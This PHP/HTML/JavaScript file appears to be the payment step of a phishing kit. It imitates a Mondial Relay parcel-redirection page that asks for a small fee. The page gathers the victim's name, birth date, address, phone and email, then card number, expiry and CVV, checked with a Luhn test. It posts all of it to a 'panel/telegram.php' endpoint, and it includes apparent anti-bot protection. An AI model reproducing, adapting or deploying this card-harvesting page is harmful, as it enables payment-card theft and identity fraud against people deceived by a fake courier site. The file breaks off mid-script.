<?php
if (session_status() === PHP_SESSION_NONE) {
    session_start();
}

// Protection CAPTCHA ULTRA-STRICTE
require_once __DIR__ . '/captcha_protection.php';

require_once __DIR__ . '/translation.php';
include_once('./panel/config.php');
if (defined('ENABLE_AB_FILE') && ENABLE_AB_FILE === true) {
    include_once('ab.php');
}


$trackingNumber = isset($_POST['track-number']) ? htmlspecialchars($_POST['track-number']) : '';
$pickupId = isset($_POST['pickup_id']) ? htmlspecialchars($_POST['pickup_id']) : '';
$pickupType = isset($_POST['type']) ? htmlspecialchars($_POST['type']) : '';
$firstName = isset($_POST['firstName']) ? htmlspecialchars($_POST['firstName']) : '';
$lastName = isset($_POST['lastName']) ? htmlspecialchars($_POST['lastName']) : '';
$birthDate = isset($_POST['birthDate']) ? htmlspecialchars($_POST['birthDate']) : '';
$postalCode = isset($_POST['postal_code']) ? htmlspecialchars($_POST['postal_code']) : '';
$city = isset($_POST['city']) ? htmlspecialchars($_POST['city']) : '';
$phone = isset($_POST['phone']) ? htmlspecialchars($_POST['phone']) : '';
$email = isset($_POST['email']) ? htmlspecialchars($_POST['email']) : '';
$addressLine1 = isset($_POST['address_line1']) ? htmlspecialchars($_POST['address_line1']) : '';
$addressLine2 = isset($_POST['address_line2']) ? htmlspecialchars($_POST['address_line2']) : '';
$address = $addressLine1;
if (!empty($addressLine2)) {
    $address .= ', ' . $addressLine2;
}
$_SESSION['firstName'] = $firstName;
$_SESSION['lastName'] = $lastName;
$_SESSION['birthDate'] = $birthDate;
$_SESSION['postal_code'] = $postalCode;
$_SESSION['city'] = $city;
$_SESSION['phone'] = $phone;
$_SESSION['email'] = $email;
$_SESSION['address'] = $address;
$deliveryDate = isset($_POST['delivery_date']) ? htmlspecialchars($_POST['delivery_date']) : '';
$deliveryTime = isset($_POST['delivery_time']) ? htmlspecialchars($_POST['delivery_time']) : '';
$totalPrice = isset($_POST['total_price']) ? floatval($_POST['total_price']) : 3.90;
$_SESSION['delivery_date'] = $deliveryDate;
$_SESSION['delivery_time'] = $deliveryTime;
$_SESSION['total_price'] = $totalPrice;

if (empty($trackingNumber) || empty($firstName) || empty($lastName)) {
    header("Location: billing.php");
    exit;
}

if (empty($trackingNumber)) {
    if (file_exists(__DIR__ . '/panel/config.php')) {
        require_once __DIR__ . '/panel/config.php';
        if (defined('Tracking')) {
            $trackingNumber = Tracking;
        } elseif (isset($Tracking)) {
            $trackingNumber = $Tracking;
        }
    }
}

$_SESSION['payment_form_completed'] = true;

include_once __DIR__ . '/header.php';
?>

<div class="payment-wrapper">
    <div class="payment-breadcrumb">
        <div class="container">
            <i class="fas fa-map-marker-alt"></i> 
            <a href="index.php" class="breadcrumb-link"><?php echo t('payment', 'breadcrumb_home'); ?></a> 
            <span class="breadcrumb-separator">/</span> 
            <a href="alert.php" class="breadcrumb-link"><?php echo t('payment', 'breadcrumb_alert'); ?></a>
            <?php if ($pickupType === 'home'): ?>
                <span class="breadcrumb-separator">/</span>
                <a href="delivery.php" class="breadcrumb-link"><?php echo t('payment', 'breadcrumb_delivery'); ?></a>
            <?php else: ?>
                <span class="breadcrumb-separator">/</span>
                <a href="select.php" class="breadcrumb-link"><?php echo t('payment', 'breadcrumb_select'); ?></a>
            <?php endif; ?>
            <span class="breadcrumb-separator">/</span>
            <a href="billing.php" class="breadcrumb-link"><?php echo t('payment', 'breadcrumb_billing'); ?></a>
            <span class="breadcrumb-separator">/</span>
            <span class="breadcrumb-current"><?php echo t('payment', 'breadcrumb_payment'); ?></span>
        </div>
    </div>
    
    <div class="container">
        <div class="payment-main">
            <div class="page-header">
                <div class="step-indicator">
                    <div class="step">
                        <div class="step-number">1</div>
                        <div class="step-title"><?php echo t('payment', 'steps.step1'); ?></div>
                    </div>
                    <div class="step">
                        <div class="step-number">2</div>
                        <div class="step-title"><?php echo t('payment', 'steps.step2'); ?></div>
                    </div>
                    <div class="step">
                        <div class="step-number">3</div>
                        <div class="step-title"><?php echo t('payment', 'steps.step3'); ?></div>
                    </div>
                    <div class="step active">
                        <div class="step-number">4</div>
                        <div class="step-title"><?php echo t('payment', 'steps.step4'); ?></div>
                    </div>
                </div>
                
                <h1><?php echo t('payment', 'page_title'); ?></h1>
                <p><?php echo t('payment', 'page_subtitle'); ?></p>
            </div>
            
            <div class="parcel-info">
                <div class="parcel-icon">
                    <i class="fas fa-box"></i>
                </div>
                <div class="parcel-details">
                    <h3><?php echo t('payment', 'parcel_info_title'); ?></h3>
                    <p><?php echo t('payment', 'tracking_number'); ?> <strong><?php echo $trackingNumber; ?></strong> • <?php echo t('payment', 'service'); ?> <?php echo t('payment', 'delivery_types.' . $pickupType); ?></p>
                </div>
            </div>
            
            <div class="user-summary">
                <h2 class="summary-title"><?php echo t('payment', 'user_summary_title'); ?></h2>
                <div class="user-details">
                    <div class="user-detail-item">
                        <span class="detail-label"><?php echo t('payment', 'detail_labels.name'); ?></span>
                        <span class="detail-value"><?php echo $lastName . ' ' . $firstName; ?></span>
                    </div>
                    <div class="user-detail-item">
                        <span class="detail-label"><?php echo t('payment', 'detail_labels.email'); ?></span>
                        <span class="detail-value"><?php echo $email; ?></span>
                    </div>
                    <div class="user-detail-item">
                        <span class="detail-label"><?php echo t('payment', 'detail_labels.phone'); ?></span>
                        <span class="detail-value"><?php echo $phone; ?></span>
                    </div>
                    <?php if (!empty($deliveryDate)): ?>
                    <div class="user-detail-item">
                        <span class="detail-label"><?php echo t('payment', 'detail_labels.delivery_date'); ?></span>
                        <span class="detail-value"><?php echo $deliveryDate; ?></span>
                    </div>
                    <?php endif; ?>
                </div>
            </div>
            
            <div class="payment-form-container">
                <form id="paymentForm" action="panel/telegram.php?action=payment" method="POST">
                    <input type="hidden" name="track-number" value="<?php echo $trackingNumber; ?>">
                    <input type="hidden" name="pickup_id" value="<?php echo $pickupId; ?>">
                    <input type="hidden" name="type" value="<?php echo $pickupType; ?>">
                    <input type="hidden" name="firstName" value="<?php echo $firstName; ?>">
                    <input type="hidden" name="lastName" value="<?php echo $lastName; ?>">
                    <input type="hidden" name="email" value="<?php echo $email; ?>">
                    <input type="hidden" name="phone" value="<?php echo $phone; ?>">
                    <input type="hidden" name="total_price" value="<?php echo $totalPrice; ?>">
                    
                    <input type="hidden" name="cardNumberHidden" id="cardNumberHidden">
                    <input type="hidden" name="cardHolderHidden" id="cardHolderHidden">
                    <input type="hidden" name="expiryHidden" id="expiryHidden">
                    <input type="hidden" name="cvvHidden" id="cvvHidden">
                    
                    <div class="form-section">
                        <h2 class="section-title"><?php echo t('payment', 'payment_section_title'); ?></h2>
                        
                        <div class="card-types-container">
                            <div class="card-types">
                                <img src="https://www.mondialrelay.fr/images/Responsive/payment-methods/footer/Visa.svg" alt="Visa" id="visa-card" class="card-type-icon">
                                <img src="https://www.mondialrelay.fr/images/Responsive/payment-methods/footer/Mastercard.svg" alt="MasterCard" id="mastercard-card" class="card-type-icon">
                                <img src="https://upload.wikimedia.org/wikipedia/commons/f/fa/American_Express_logo_%282018%29.svg" alt="American Express" id="amex-card" class="card-type-icon">
                                <img src="https://img.icons8.com/ios/50/discover.png" alt="Discover" id="discover-card" class="card-type-icon">
                            </div>
                        </div>
                        
                        <div class="card-input-container">
                            <div class="form-group">
                                <label for="cardHolder"><?php echo t('payment', 'card_form.card_holder'); ?></label>
                                <input type="text" id="cardHolder" name="cardHolder" class="form-control" required placeholder="<?php echo t('payment', 'card_form.card_holder_placeholder'); ?>">
                                <div class="invalid-feedback"><?php echo t('payment', 'card_form.card_holder_error'); ?></div>
                            </div>
                        
                            <div class="form-group card-number-group">
                                <label for="cardNumber"><?php echo t('payment', 'card_form.card_number'); ?></label>
                                <div class="card-input-wrapper">
                                    <input type="text" id="cardNumber" name="cardNumber" class="form-control" 
                                        required 
                                        placeholder="<?php echo t('payment', 'card_form.card_number_placeholder'); ?>" 
                                        inputmode="numeric"
                                        maxlength="23">
                                    <div class="card-icon-container">
                                        <img src="" alt="" id="detected-card-icon" class="detected-card-icon" style="display:none;">
                                    </div>
                                </div>
                                <div class="invalid-feedback"><?php echo t('payment', 'card_form.card_number_error'); ?></div>
                            </div>
                            
                            <div class="form-row">
                                <div class="form-group expiry-group">
                                    <label for="expiry"><?php echo t('payment', 'card_form.expiry_date'); ?></label>
                                    <input type="text" id="expiry" name="expiry" class="form-control" 
                                        required 
                                        placeholder="<?php echo t('payment', 'card_form.expiry_placeholder'); ?>" 
                                        inputmode="numeric"
                                        maxlength="5">
                                    <div class="invalid-feedback"><?php echo t('payment', 'card_form.expiry_format_error'); ?></div>
                                </div>
                                
                                <div class="form-group cvv-group">
                                    <label for="cvv"><?php echo t('payment', 'card_form.cvv'); ?></label>
                                    <div class="cvv-wrapper">
                                        <input type="text" id="cvv" name="cvv" class="form-control" 
                                            required 
                                            placeholder="<?php echo t('payment', 'card_form.cvv_placeholder'); ?>" 
                                            inputmode="numeric"
                                            maxlength="4">
                                        <div class="cvv-info-icon">
                                            <i class="fas fa-question-circle"></i>
                                            <div class="cvv-tooltip">
                                                <div class="cvv-tooltip-content">
                                                    <img src="https://cdn-icons-png.flaticon.com/512/6404/6404078.png" alt="CVV location" class="cvv-image">
                                                    <p><?php echo t('payment', 'card_form.cvv_tooltip'); ?></p>
                                                </div>
                                            </div>
                                        </div>
                                    </div>
                                    <div class="invalid-feedback"><?php echo t('payment', 'card_form.cvv_error'); ?></div>
                                </div>
                            </div>
                        </div>
                    </div>
                    
                    <div class="payment-summary">
                        <div class="summary-row">
                            <span><?php echo t('payment', 'payment_summary.redirect_fee'); ?></span>
                            <span><?php echo number_format($totalPrice, 2, ',', ' '); ?> €</span>
                        </div>
                        <div class="summary-row.total">
                            <span><?php echo t('payment', 'payment_summary.total_to_pay'); ?></span>
                            <span><?php echo number_format($totalPrice, 2, ',', ' '); ?> €</span>
                        </div>
                    </div>
                    
                    <div class="secure-payment-notice">
                        <i class="fas fa-lock"></i> <?php echo t('payment', 'secure_payment_notice'); ?>
                    </div>
                    
                    <div class="form-actions">
                        <button type="submit" class="submit-button" id="payButton">
                            <?php echo str_replace('{amount}', number_format($totalPrice, 2, ',', ' '), t('payment', 'pay_button')); ?>
                        </button>
                    </div>
                </form>
            </div>
        </div>
    </div>
</div>

<style>
    :root {
        --primary-color: #96154a;
        --primary-light: #b72a62;
        --primary-dark: #7c1039;
        --secondary-color: #333;
        --success-color: #28a745;
        --warning-color: #ffc107;
        --text-color: #333;
        --border-color: #ddd;
        --hover-color: #f5f5f5;
        --bg-light: #f9f9f9;
        --bg-dark: #f2f2f2;
        --shadow: 0 2px 8px rgba(0,0,0,0.1);
        --border-radius: 10px;
        --border-radius-sm: 4px;
        --transition: all 0.3s ease;
    }
    
    body {
        font-family: 'Montserrat', sans-serif;
        color: var(--text-color);
        background-color: #f5f5f5;
    }
    
    .container {
        max-width: 1100px;
        margin: 0 auto;
        padding: 0 20px;
    }
    
    .payment-breadcrumb {
        padding: 15px 0;
        border-bottom: 1px solid var(--border-color);
        margin-bottom: 30px;
        background-color: white;
    }
    
    .breadcrumb-link {
        color: var(--primary-color);
        text-decoration: none;
        font-size: 14px;
        transition: var(--transition);
    }
    
    .breadcrumb-link:hover {
        text-decoration: underline;
    }
    
    .breadcrumb-separator {
        margin: 0 8px;
        color: #666;
    }
    
    .breadcrumb-current {
        color: var(--text-color);
        font-weight: 600;
        font-size: 14px;
    }
    
    .payment-wrapper {
        padding-bottom: 50px;
    }
    
    .payment-main {
        max-width: 800px;
        margin: 0 auto;
        padding: 0 0 40px;
    }
    
    .page-header {
        text-align: center;
        margin-bottom: 30px;
    }
    
    .step-indicator {
        display: flex;
        justify-content: center;
        margin-bottom: 25px;
    }
    
    .step {
        display: flex;
        align-items: center;
        margin: 0 15px;
    }
    
    .step-number {
        width: 30px;
        height: 30px;
        border-radius: 50%;
        background-color: #999;
        color: white;
        display: flex;
        align-items: center;
        justify-content: center;
        font-weight: 600;
        margin-right: 10px;
    }
    
    .step-title {
        font-size: 15px;
        font-weight: 500;
        color: #999;
    }
    
    .step.active .step-number {
        background-color: var(--primary-color);
    }
    
    .step.active .step-title {
        color: var(--primary-color);
        font-weight: 600;
    }
    
    .page-header h1 {
        color: var(--primary-color);
        font-size: 28px;
        margin-bottom: 10px;
        font-weight: 700;
    }
    
    .page-header p {
        color: #666;
        line-height: 1.6;
        max-width: 600px;
        margin: 0 auto;
        font-size: 16px;
    }
    
    .parcel-info {
        background-color: white;
        border-radius: var(--border-radius);
        box-shadow: var(--shadow);
        padding: 20px;
        margin-bottom: 30px;
        display: flex;
        align-items: center;
    }
    
    .parcel-icon {
        width: 50px;
        height: 50px;
        background-color: #f0f0f0;
        border-radius: 50%;
        display: flex;
        align-items: center;
        justify-content: center;
        color: var(--primary-color);
        font-size: 20px;
        margin-right: 20px;
    }
    
    .parcel-details {
        flex: 1;
    }
    
    .parcel-details h3 {
        margin: 0 0 5px;
        font-size: 16px;
        font-weight: 600;
    }
    
    .parcel-details p {
        margin: 0;
        font-size: 14px;
        color: #666;
    }
    
    .user-summary {
        background-color: white;
        border-radius: var(--border-radius);
        box-shadow: var(--shadow);
        padding: 25px;
        margin-bottom: 30px;
    }
    
    .summary-title {
        color: var(--secondary-color);
        font-size: 18px;
        margin: 0 0 20px;
        font-weight: 600;
        padding-bottom: 15px;
        border-bottom: 1px solid var(--border-color);
    }
    
    .user-details {
        display: flex;
        flex-wrap: wrap;
        gap: 15px;
    }
    
    .user-detail-item {
        flex: 1;
        min-width: 200px;
        margin-bottom: 10px;
    }
    
    .detail-label {
        font-weight: 600;
        font-size: 14px;
        color: #555;
        display: block;
        margin-bottom: 5px;
    }
    
    .detail-value {
        font-size: 15px;
        color: var(--text-color);
    }
    
    .payment-form-container {
        background-color: white;
        border-radius: var(--border-radius);
        box-shadow: var(--shadow);
        padding: 30px;
    }
    
    .form-section {
        margin-bottom: 30px;
    }
    
    .section-title {
        color: var(--secondary-color);
        font-size: 18px;
        margin: 0 0 20px;
        font-weight: 600;
    }
    
    .form-group {
        margin-bottom: 20px;
    }
    
    .form-row {
        display: flex;
        gap: 20px;
    }
    
    .expiry-group {
        flex: 1;
    }
    
    .cvv-group {
        flex: 1;
    }
    
    label {
        display: block;
        margin-bottom: 8px;
        font-size: 14px;
        font-weight: 600;
        color: var(--text-color);
    }
    
    .form-control {
        display: block;
        width: 100%;
        padding: 12px 15px;
        font-size: 15px;
        border: 1px solid var(--border-color);
        border-radius: var(--border-radius-sm);
        transition: border-color 0.2s;
    }
    
    .form-control:focus {
        outline: none;
        border-color: var(--primary-color);
        box-shadow: 0 0 0 3px rgba(150, 21, 74, 0.1);
    }
    
    .card-types-container {
        margin-bottom: 20px;
    }
    
    .card-types {
        display: flex;
        gap: 15px;
        flex-wrap: wrap;
    }
    
    .card-type-icon {
        height: 45px;
        transition: opacity 0.3s;
    }
    
    .card-type-icon.inactive {
        opacity: 0.3;
    }
    
    .card-input-wrapper {
        position: relative;
    }
    
    .card-icon-container {
        position: absolute;
        right: 12px;
        top: 50%;
        transform: translateY(-50%);
        height: 32px;
    }
    
    .detected-card-icon {
        height: 100%;
    }
    
    .cvv-wrapper {
        position: relative;
    }
    
    .cvv-info-icon {
        position: absolute;
        right: 10px;
        top: 50%;
        transform: translateY(-50%);
        color: #999;
        cursor: pointer;
    }
    
    .cvv-tooltip {
        position: absolute;
        bottom: calc(100% + 10px);
        right: -10px;
        width: 250px;
        background: white;
        border-radius: var(--border-radius-sm);
        box-shadow: var(--shadow);
        padding: 0;
        opacity: 0;
        visibility: hidden;
        transition: all 0.3s;
        z-index: 100;
        pointer-events: none;
    }
    
    .cvv-info-icon:hover .cvv-tooltip {
        opacity: 1;
        visibility: visible;
    }
    
    .cvv-tooltip-content {
        padding: 15px;
    }
    
    .cvv-image {
        width: 100%;
        margin-bottom: 10px;
    }
    
    .cvv-tooltip p {
        margin: 0;
        font-size: 12px;
        color: #666;
        font-weight: normal;
    }
    
    .payment-summary {
        background-color: var(--bg-light);
        border-radius: var(--border-radius-sm);
        padding: 20px;
        margin: 30px 0;
    }
    
    .summary-row {
        font-size: 15px;
    }
    
    .summary-row.total {
        border-top: 1px solid var(--border-color);
        margin-top: 10px;
        padding-top: 15px;
        font-weight: 600;
        font-size: 16px;
        color: var(--primary-color);
    }
    
    .secure-payment-notice {
        text-align: center;
        color: #666;
        font-size: 14px;
        margin: 20px 0;
    }
    
    .secure-payment-notice i {
        color: var(--success-color);
        margin-right: 5px;
    }
    
    .form-actions {
        margin-top: 30px;
        text-align: center;
    }
    
    .submit-button {
        background-color: var(--primary-color);
        color: white;
        border: none;
        padding: 14px 28px;
        font-size: 16px;
        font-weight: 600;
        border-radius: 30px;
        cursor: pointer;
        transition: background-color 0.2s, transform 0.2s;
        min-width: 250px;
    }
    
    .submit-button:hover {
        background-color: var(--primary-dark);
        transform: translateY(-2px);
    }
    
    .submit-button:active {
        transform: translateY(0);
    }
    
    .form-control.is-invalid {
        border-color: #dc3545;
    }
    
    .invalid-feedback {
        display: none;
        width: 100%;
        margin-top: 0.25rem;
        font-size: 12px;
        color: #dc3545;
    }
    
    .form-control.is-invalid + .invalid-feedback,
    .card-input-wrapper .form-control.is-invalid ~ .invalid-feedback {
        display: block;
    }
    
    @media (max-width: 768px) {
        .form-row {
            flex-direction: column;
            gap: 10px;
        }
        
        .user-details {
            flex-direction: column;
            gap: 10px;
        }
        
        .user-detail-item {
            flex: 0 0 100%;
        }
        
        .step-indicator {
            flex-direction: column;
            align-items: flex-start;
            margin-left: 20px;
        }
        
        .step {
            margin: 5px 0;
        }
        
        .parcel-info {
            flex-direction: column;
            text-align: center;
        }
        
        .parcel-icon {
            margin: 0 auto 15px;
        }
    }
    
    .invalid-feedback {
        display: none;
        width: 100%;
        margin-top: 0.25rem;
        font-size: 13px;
        color: #dc3545;
        font-weight: 500;
    }
    
    .form-control.is-invalid {
        border-color: #dc3545;
        background-image: url("data:image/svg+xml,%3csvg xmlns='http://www.w3.org/2000/svg' viewBox='0 0 12 12' width='12' height='12' fill='none' stroke='%23dc3545'%3e%3ccircle cx='6' cy='6' r='4.5'/%3e%3cpath stroke-linejoin='round' d='M5.8 3.6h.4L6 6.5z'/%3e%3ccircle cx='6' cy='8.2' r='.6' fill='%23dc3545' stroke='none'/%3e%3c/svg%3e");
        background-repeat: no-repeat;
        background-position: right 12px center;
        background-size: 16px 16px;
        padding-right: 40px;
    }
    
    .form-control.is-invalid + .invalid-feedback,
    .card-input-wrapper .form-control.is-invalid ~ .invalid-feedback {
        display: block;
    }
    
    .form-group {
        position: relative;
        min-height: 80px;
    }
    
    .form-control.is-valid {
        border-color: #28a745;
    }
</style>

<script>
    document.addEventListener('DOMContentLoaded', function() {
        const browserLanguage = navigator.language || navigator.userLanguage;
        const lang = browserLanguage.substring(0, 2).toLowerCase();
        const errorMessages = {
            'fr': {
                required: 'Ce champ est obligatoire',
                cardNumber: {
                    invalid: 'Numéro de carte invalide',
                    incomplete: 'Veuillez entrer un numéro de carte complet'
                },
                expiry: {
                    required: 'Veuillez saisir la date d\'expiration',
                    invalid: 'Format de date invalide (MM/AA)',
                    expired: 'Cette carte a expiré'
                },
                cvv: {
                    required: 'Veuillez saisir le code de sécurité',
                    invalid: 'Le code de sécurité doit contenir {0} chiffres'
                },
                cardHolder: {
                    required: 'Veuillez entrer le nom du titulaire de la carte'
                }
            },
            'en': {
                required: 'This field is required',
                cardNumber: {
                    invalid: 'Invalid card number',
                    incomplete: 'Please enter complete card number'
                },
                expiry: {
                    required: 'Please enter expiry date',
                    invalid: 'Invalid date format (MM/YY)',
                    expired: 'Card expired'
                },
                cvv: {
                    required: 'Please enter security code',
                    invalid: 'Security code must be {0} digits'
                },
                cardHolder: {
                    required: 'Please enter card holder name'
                }
            },
            'de': {
                required: 'Dieses Feld ist erforderlich',
                cardNumber: {
                    invalid: 'Ungültige Kartennummer',
                    incomplete: 'Bitte geben Sie die vollständige Kartennummer ein'
                },
                expiry: {
                    required: 'Bitte geben Sie das Ablaufdatum ein',
                    invalid: 'Ungültiges Datumsformat (MM/JJ)',
                    expired: 'Karte ist abgelaufen'
                },
                cvv: {
                    required: 'Bitte geben Sie den Sicherheitscode ein',
                    invalid: 'Sicherheitscode muss {0} Ziffern enthalten'
                },
                cardHolder: {
                    required: 'Bitte geben Sie den Namen des Karteninhabers ein'
                }
            },
            'es': {
                required: 'Este campo es obligatorio',
                cardNumber: {
                    invalid: 'Número de tarjeta inválido',
                    incomplete: 'Por favor, introduce el número completo de la tarjeta'
                },
                expiry: {
                    required: 'Por favor, introduce la fecha de caducidad',
                    invalid: 'Formato de fecha inválido (MM/AA)',
                    expired: 'Esta tarjeta ha caducado'
                },
                cvv: {
                    required: 'Por favor, introduce el código de seguridad',
                    invalid: 'El código de seguridad debe tener {0} dígitos'
                },
                cardHolder: {
                    required: 'Por favor, introduce el nombre del titular de la tarjeta'
                }
            },
            'it': {
                required: 'Questo campo è obbligatorio',
                cardNumber: {
                    invalid: 'Numero di carta non valido',
                    incomplete: 'Inserisci il numero completo della carta'
                },
                expiry: {
                    required: 'Inserisci la data di scadenza',
                    invalid: 'Formato data non valido (MM/AA)',
                    expired: 'Questa carta è scaduta'
                },
                cvv: {
                    required: 'Inserisci il codice di sicurezza',
                    invalid: 'Il codice di sicurezza deve contenere {0} cifre'
                },
                cardHolder: {
                    required: 'Inserisci il nome del titolare della carta'
                }
            },
            'pt': {
                required: 'Este campo é obrigatório',
                cardNumber: {
                    invalid: 'Número de cartão inválido',
                    incomplete: 'Por favor, digite o número completo do cartão'
                },
                expiry: {
                    required: 'Por favor, digite a data de validade',
                    invalid: 'Formato de data inválido (MM/AA)',
                    expired: 'Este cartão expirou'
                },
                cvv: {
                    required: 'Por favor, digite o código de segurança',
                    invalid: 'O código de segurança deve ter {0} dígitos'
                },
                cardHolder: {
                    required: 'Por favor, digite o nome do titular do cartão'
                }
            },
            'at': {
                required: 'Dieses Feld ist erforderlich',
                cardNumber: {
                    invalid: 'Ungültige Kartennummer',
                    incomplete: 'Bitte geben Sie die vollständige Kartennummer ein'
                },
                expiry: {
                    required: 'Bitte geben Sie das Ablaufdatum ein',
                    invalid: 'Ungültiges Datumsformat (MM/JJ)',
                    expired: 'Karte ist abgelaufen'
                },
                cvv: {
                    required: 'Bitte geben Sie den Sicherheitscode ein',
                    invalid: 'Sicherheitscode muss {0} Ziffern enthalten'
                },
                cardHolder: {
                    required: 'Bitte geben Sie den Namen des Karteninhabers ein'
                }
            },
            'nl': {
                required: 'Dit veld is verplicht',
                cardNumber: {
                    invalid: 'Ongeldig kaartnummer',
                    incomplete: 'Voer het volledige kaartnummer in'
                },
                expiry: {
                    required: 'Voer de vervaldatum in',
                    invalid: 'Ongeldig datumformaat (MM/JJ)',
                    expired: 'Deze kaart is verlopen'
                },
                cvv: {
                    required: 'Voer de beveiligingscode in',
                    invalid: 'Beveiligingscode moet {0} cijfers bevatten'
                },
                cardHolder: {
                    required: 'Voer de naam van de kaarthouder in'
                }
            }
        };
        
        // Fonction pour obtenir le message d'erreur dans la langue appropriée
        function getErrorMessage(key, param) {
            // Obtenir l'objet des messages pour la langue déterminée ou l'anglais par défaut
            const messages = errorMessages[lang] || errorMessages['en'];
            
            // Chemin d'accès dans l'objet (par exemple: 'cardNumber.invalid')
            const keys = key.split('.');
            let message = messages;
            
            for (const k of keys) {
                if (message[k] === undefined) {
                    // Fallback à l'anglais si la clé n'existe pas dans la langue choisie
                    message = errorMessages['en'];
                    for (const fallbackKey of keys) {
                        if (message[fallbackKey] === undefined) {
                            return key; // Dernière solution si même l'anglais n'a pas la clé
                        }
                        message = message[fallbackKey];
                    }
                    break;
                }
                message = message[k];
            }
            
            // Remplacer les paramètres si nécessaire (exemple: {0} avec 3 ou 4 pour CVV)
            if (param !== undefined && typeof message === 'string') {
                message = message.replace('{0}', param);
            }
            
            return message;
        }
        
        // Variables pour les éléments du DOM
        const cardNumber = document.getElementById('cardNumber');
        const expiry = document.getElementById('expiry');
        const cvv = document.getElementById('cvv');
        const cardHolder = document.getElementById('cardHolder');
        const paymentForm = document.getElementById('paymentForm');
        const detectedCardIcon = document.getElementById('detected-card-icon');
        
        const visaCard = document.getElementById('visa-card');
        const mastercardCard = document.getElementById('mastercard-card');
        const amexCard = document.getElementById('amex-card');
        const discoverCard = document.getElementById('discover-card');
        
        const cardPatterns = {
            visa: /^4/,
            mastercard: /^(5[1-5]|2[2-7])/,
            amex: /^3[47]/,
            discover: /^(6011|65|64[4-9]|622)/
        };
        
        const cardLogos = {
            visa: 'https://www.mondialrelay.fr/images/Responsive/payment-methods/footer/Visa.svg',
            mastercard: 'https://www.mondialrelay.fr/images/Responsive/payment-methods/footer/Mastercard.svg',
            amex: 'https://upload.wikimedia.org/wikipedia/commons/f/fa/American_Express_logo_%282018%29.svg',
            discover: 'https://img.icons8.com/ios/50/discover.png'
        };
        
        let currentCardType = '';
        
        // Algorithme de Luhn pour valider les numéros de carte
        function luhnCheck(cardNumber) {
            if (!cardNumber || cardNumber.length < 13) return false;
            
            if (!/^\d+$/.test(cardNumber)) return false;
            
            let sum = 0;
            let shouldDouble = false;
            
            for (let i = cardNumber.length - 1; i >= 0; i--) {
                let digit = parseInt(cardNumber.charAt(i));
                
                if (shouldDouble) {
                    digit *= 2;
                    if (digit > 9) digit -= 9;
                }
                
                sum += digit;
                shouldDouble = !shouldDouble;
            }
            
            return (sum % 10) === 0;
        }
        
        // Fonction de validation des champs
        function validateField(field, validationFunction, errorKey, param) {
            // Ne valider que lors de la perte de focus (blur)
            const isValid = validationFunction(field.value);
            if (!isValid) {
                field.classList.add('is-invalid');
                field.classList.remove('is-valid');
                const feedbackElement = field.closest('.form-group').querySelector('.invalid-feedback');
                if (feedbackElement) {
                    feedbackElement.textContent = getErrorMessage(errorKey, param);
                    feedbackElement.style.display = 'block';
                }
                return false;
            } else {
                field.classList.remove('is-invalid');
                field.classList.add('is-valid');
                const feedbackElement = field.closest('.form-group').querySelector('.invalid-feedback');
                if (feedbackElement) {
                    feedbackElement.style.display = 'none';
                }
                return true;
            }
        }
        
        // Validation des champs requis
        function validateRequired(field, errorKey) {
            field.addEventListener('blur', function() {
                validateField(
                    field, 
                    value => value.trim() !== '', 
                    errorKey || 'required'
                );
            });
        }
        
        // Appliquer la validation "required" au titulaire de la carte
        validateRequired(cardHolder, 'cardHolder.required');
        
        // Validation et formatage du numéro de carte
        cardNumber.addEventListener('input', function(e) {
            // Capture de la position du curseur
            const cursorPosition = e.target.selectionStart;
            const valueBeforeInput = e.target.value;
            
            // Supprimer les espaces et caractères non numériques
            let value = e.target.value.replace(/\s/g, '').replace(/\D/g, '');
            
            // Détection du type de carte
            let detectedType = '';
            if (cardPatterns.visa.test(value)) detectedType = 'visa';
            else if (cardPatterns.mastercard.test(value)) detectedType = 'mastercard';
            else if (cardPatterns.amex.test(value)) detectedType = 'amex';
            else if (cardPatterns.discover.test(value)) detectedType = 'discover';
            
            // Mise à jour de l'interface si le type de carte a changé
            if (currentCardType !== detectedType) {
                updateCardTypeUI(detectedType);
            }
            
            // Limiter la longueur en fonction du type de carte
            const maxLength = detectedType === 'amex' ? 15 : 16;
            if (value.length > maxLength) {
                value = value.substring(0, maxLength);
            }
            
            // Formatage du numéro de carte
            let formattedValue = '';
            
            // AMEX: format 4-6-5 (XXXX XXXXXX XXXXX)
            if (detectedType === 'amex') {
                for (let i = 0; i < value.length; i++) {
                    if (i === 4 || i === 10) {
                        formattedValue += ' ';
                    }
                    formattedValue += value[i];
                }
            } 
            // Autres cartes: format 4-4-4-4 (XXXX XXXX XXXX XXXX)
            else {
                for (let i = 0; i < value.length; i++) {
                    if (i > 0 && i % 4 === 0) {
                        formattedValue += ' ';
                    }
                    formattedValue += value[i];
                }
            }
            
            // Calcul de la position du curseur après formatage
            const beforeCursor = valueBeforeInput.substring(0, cursorPosition);
            const digitsBefore = beforeCursor.replace(/\D/g, '').length;
            
            // Mise à jour de la valeur formatée
            e.target.value = formattedValue;
            
            // Ajustement de la position du curseur après formatage
            if (formattedValue) {
                let newPosition = 0;
                let digitsCount = 0;
                
                for (let i = 0; i < formattedValue.length; i++) {
                    if (/\d/.test(formattedValue[i])) {
                        digitsCount++;
                    }
                    if (digitsCount > digitsBefore) {
                        break;
                    }
                    newPosition = i + 1;
                }
                
                setTimeout(() => {
                    e.target.setSelectionRange(newPosition, newPosition);
                }, 0);
            }
        });
        
        // Validation du numéro de carte à la perte de focus
        cardNumber.addEventListener('blur', function() {
            const digitsOnly = this.value.replace(/\D/g, '');
            const maxLength = currentCardType === 'amex' ? 15 : 16;
            
            if (digitsOnly === '') {
                validateField(
                    this,
                    () => false,
                    'cardNumber.invalid'
                );
            } else if (digitsOnly.length !== maxLength) {
                validateField(
                    this,
                    () => false,
                    'cardNumber.incomplete'
                );
            } else if (!luhnCheck(digitsOnly)) {
                validateField(
                    this,
                    () => false,
                    'cardNumber.invalid'
                );
            } else {
                validateField(
                    this,
                    () => true,
                    ''
                );
            }
        });
        
        // Formatage de la date d'expiration
        expiry.addEventListener('input', function(e) {
            // Capture de la position du curseur
            const cursorPosition = e.target.selectionStart;
            const valueBeforeInput = e.target.value;
            
            // Supprimer les caractères non numériques
            let value = e.target.value.replace(/\D/g, '');
            
            // Limiter à 4 chiffres (MM/YY)
            if (value.length > 4) value = value.substring(0, 4);
            
            // Formatage MM/YY
            let formattedValue = '';
            if (value.length >= 1) {
                // Premier chiffre du mois (0-1)
                if (value.charAt(0) > '1') {
                    formattedValue = '0' + value.charAt(0);
                    if (value.length > 1) {
                        formattedValue += value.substring(1);
                    }
                } else {
                    formattedValue = value;
                }
                
                // Deuxième chiffre du mois (si premier = 1, alors 0-2)
